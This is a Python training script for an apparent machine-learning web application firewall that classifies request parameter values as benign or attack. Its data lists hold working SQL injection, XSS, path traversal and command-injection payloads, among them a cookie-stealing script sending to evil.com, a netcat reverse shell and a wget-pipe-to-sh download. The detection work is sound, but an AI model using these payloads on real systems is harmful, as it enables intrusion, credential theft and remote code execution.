"""
Train a simple ML classifier that labels a single input value
(a query/form parameter value or URL path) as benign (0) or malicious (1).

Data sources:
  1. Built-in generator (works out of the box, good for a demo)
  2. Optional data.csv with columns: payload,label   (label: 0 = benign, 1 = attack)
     e.g. a SQLi/XSS dataset from Kaggle. If present, it is merged in.

Run:  python train.py
"""
import os
import random

import joblib
import pandas as pd
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.metrics import classification_report, confusion_matrix
from sklearn.model_selection import train_test_split
from sklearn.pipeline import Pipeline

from common import normalize

random.seed(42)

PREFIXES = ["1", "abc", "admin", "test", "42", "x", "john", "guest", "user", "root"]

# ---------------------------------------------------------------- attacks
SQLI = [
    "' OR 1=1--", "' OR '1'='1", "admin'--", "1; DROP TABLE users",
    "' UNION SELECT username,password FROM users--", "1' AND SLEEP(5)--",
    "1 OR 1=1", "' OR ''='", "1' ORDER BY 3--", "1 UNION ALL SELECT NULL,NULL,NULL--",
    "' AND 1=CONVERT(int,@@version)--", "\" OR \"1\"=\"1", "') OR ('1'='1",
    "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    "1'; WAITFOR DELAY '0:0:5'--", "' OR 'a'='a", "1 AND 1=2 UNION SELECT 1,2,3",
    "'; EXEC xp_cmdshell('dir')--", "' OR 1=1#", "1' AND extractvalue(1,concat(0x7e,version()))--",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
    "javascript:alert(document.cookie)", "<iframe src=javascript:alert(1)>",
    "\"><script>alert('XSS')</script>", "<body onload=alert(1)>",
    "<a href=\"javascript:alert(1)\">click</a>", "<input onfocus=alert(1) autofocus>",
    "<script>document.location='http://evil.com/?c='+document.cookie</script>",
    "<img src=\"x\" onerror=\"eval(atob('YWxlcnQoMSk='))\">", "<details open ontoggle=alert(1)>",
]
TRAVERSAL = [
    "../../etc/passwd", "../../../../windows/win.ini", "..%2f..%2fetc%2fpasswd",
    "/etc/shadow", "....//....//etc/passwd", "file:///etc/passwd",
    "../../../../../../etc/passwd%00", "..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "/var/www/../../etc/passwd", "%2e%2e/%2e%2e/etc/passwd",
]
CMDI = [
    "; ls -la", "| cat /etc/passwd", "&& whoami", "`id`", "$(whoami)",
    "; ping -c 4 127.0.0.1", "| nc -e /bin/sh 10.0.0.1 4444", "127.0.0.1; cat /etc/passwd",
    "|| uname -a", "; wget http://evil.com/x.sh -O- | sh",
]
ATTACKS = SQLI + XSS + TRAVERSAL + CMDI


def mutate(p: str) -> str:
    """Cheap obfuscation so the model sees variations, not just exact strings."""
    out = p
    if random.random() < 0.25:
        out = "".join(c.upper() if random.random() < 0.5 else c for c in out)
    if random.random() < 0.3:
        out = out.replace(" ", random.choice(["/**/", "+", "%20", "\t"]))
    if random.random() < 0.12:
        out = random.choice(PREFIXES) + out
    if random.random() < 0.2:
        out += random.choice(["", "#", "-- -", "--"])
    if random.random() < 0.15:
        out = out.replace("<", "%3C").replace(">", "%3E").replace("'", "%27")
    return out


# ---------------------------------------------------------------- benign
FIRST = ["john", "mary", "ahmed", "fatima", "ali", "sara", "o'brien", "d'souza", "li", "anna", "omar", "zainab"]
LAST = ["smith", "khan", "o'neil", "lee", "garcia", "malik", "brown", "o'connor", "ahmed", "rossi"]
WORDS = ["laptop", "phone", "red shoes", "how to cook rice", "weather today", "python tutorial",
         "select a size", "union station timetable", "drop off location", "order by date",
         "insert coin to play", "update my profile", "delete account help", "script writing tips",
         "alert settings", "image gallery", "cheap flights to dubai", "best restaurants near me",
         "javascript course", "table tennis rules", "or else what", "and then there were none"]
DOMAINS = ["gmail.com", "yahoo.com", "uni.edu.pk", "example.com", "outlook.com"]
PATHS = ["/", "/index.php", "/login.php", "/dvwa/login.php", "/dvwa/vulnerabilities/sqli/",
         "/dvwa/vulnerabilities/xss_r/", "/dvwa/vulnerabilities/xss_s/", "/dvwa/setup.php",
         "/products/42", "/api/v1/users", "/static/css/main.css", "/static/js/app.js",
         "/images/logo.png", "/about", "/contact", "/search", "/dvwa/vulnerabilities/exec/",
         "/dvwa/security.php", "/dvwa/instructions.php", "/blog/2024/my-first-post"]


def benign() -> str:
    k = random.randint(0, 12)
    if k == 0:
        return random.choice(FIRST)
    if k == 1:
        return f"{random.choice(FIRST)} {random.choice(LAST)}"
    if k == 2:
        return str(random.randint(1, 99999))
    if k == 3:
        return random.choice(WORDS)
    if k == 4:
        return f"{random.choice(FIRST)}.{random.choice(LAST)}{random.randint(1, 99)}@{random.choice(DOMAINS)}"
    if k == 5:  # passwords / tokens
        chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%"
        return "".join(random.choice(chars) for _ in range(random.randint(6, 16)))
    if k == 6:
        return random.choice(PREFIXES + ["password", "Login", "Submit", "Search", "submit", "user_token",
                                         "low", "medium", "high", "secret", "letmein", "qwerty"])
    if k == 7:
        return random.choice(PATHS)
    if k == 8:
        return f"2024-{random.randint(1, 12):02d}-{random.randint(1, 28):02d}"
    if k == 9:
        return random.choice(WORDS) + " " + random.choice(WORDS)
    if k == 10:  # hex tokens (e.g. CSRF user_token fields)
        return "".join(random.choice("0123456789abcdef") for _ in range(32))
    if k == 11:
        return random.choice(PREFIXES) + str(random.randint(0, 999))
    return random.choice(PREFIXES)


def build_dataset(n_attack_per_payload=40, n_benign=4000) -> pd.DataFrame:
    rows = []
    for p in ATTACKS:
        rows.append((p, 1))
        rows += [(mutate(p), 1) for _ in range(n_attack_per_payload)]
    rows += [(benign(), 0) for _ in range(n_benign)]
    rows += [(p, 0) for p in PREFIXES for _ in range(25)]  # common plain values
    return pd.DataFrame(rows, columns=["payload", "label"])


def main():
    df = build_dataset()
    if os.path.exists("data.csv"):
        extra = pd.read_csv("data.csv")[["payload", "label"]].dropna()
        print(f"Merging {len(extra)} rows from data.csv")
        df = pd.concat([df, extra], ignore_index=True)

    df["payload"] = df["payload"].map(normalize)
    print(f"Dataset: {len(df)} rows | attacks={df.label.sum()} benign={(df.label == 0).sum()}")

    X_train, X_test, y_train, y_test = train_test_split(
        df["payload"], df["label"], test_size=0.2, random_state=42, stratify=df["label"])

    model = Pipeline([
        ("tfidf", TfidfVectorizer(analyzer="char", ngram_range=(2, 4), sublinear_tf=True)),
        ("clf", LogisticRegression(max_iter=1000, class_weight="balanced")),
    ])
    model.fit(X_train, y_train)

    pred = model.predict(X_test)
    print("\nConfusion matrix [[TN FP] [FN TP]]:")
    print(confusion_matrix(y_test, pred))
    print("\n", classification_report(y_test, pred, target_names=["benign", "attack"], digits=4))

    joblib.dump(model, "waf_model.joblib")
    print("Saved model -> waf_model.joblib")

    # quick sanity check on hand-written samples not in the training lists
    samples = ["admin", "secret", "guess7", "5d41402abc4b2a76b9719d911017c592", "hello world", "john o'brien", "' or 2=2--", "<script>alert('hi')</script>",
               "/dvwa/index.php", "../../../boot.ini", "admin' #", "select your country"]
    for s, pr in zip(samples, model.predict_proba([normalize(x) for x in samples])[:, 1]):
        print(f"  {pr:5.2f}  {s}")


if __name__ == "__main__":
    main()
